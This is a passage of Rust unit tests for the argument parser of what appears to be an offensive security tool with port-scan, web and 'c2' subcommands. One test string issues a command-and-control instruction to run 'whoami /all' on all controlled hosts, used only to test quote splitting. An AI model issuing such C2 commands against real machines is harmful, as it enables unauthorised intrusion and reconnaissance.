        let e = dispatch(&toks("ports --formt c 10.0.0.5")).unwrap_err().to_string();
        assert!(e.contains("did you mean `--format`?"), "{e}");
        let e = parse("ports", &toks("-P abc 10.0.0.5")).unwrap_err().to_string();
        assert!(e.contains("-P expects a number"), "{e}");
        let e = parse("ports", &toks("-Z 10.0.0.5")).unwrap_err().to_string();
        assert!(e.contains("unknown option -Z"), "{e}");
        let e = check_options("ports", &parse("ports", &toks("-d 10.0.0.5")).unwrap())
            .unwrap_err()
            .to_string();
        assert!(e.contains("ports does not take -d"), "{e}");
        assert!(split("web \"unbalanced").unwrap_err().to_string().contains("unbalanced quote"));
    }

    #[test]
    fn host_port_forms() {
        assert_eq!(split_hostport("8080"), Some(("127.0.0.1".to_string(), 8080)));
        assert_eq!(
            split_hostport("0.0.0.0:9000"),
            Some(("0.0.0.0".to_string(), 9000))
        );
        assert_eq!(split_hostport("[::1]:9000"), Some(("::1".to_string(), 9000)));
        assert_eq!(split_hostport("::1"), None);
        assert_eq!(split_hostport(""), None);
    }

    #[test]
    fn quotes_group_a_command_line() {
        assert_eq!(
            split("c2 run all \"whoami /all\"").unwrap(),
            vec!["c2", "run", "all", "whoami /all"]
        );
        assert!(split("web \"unbalanced").is_err());
    }
}
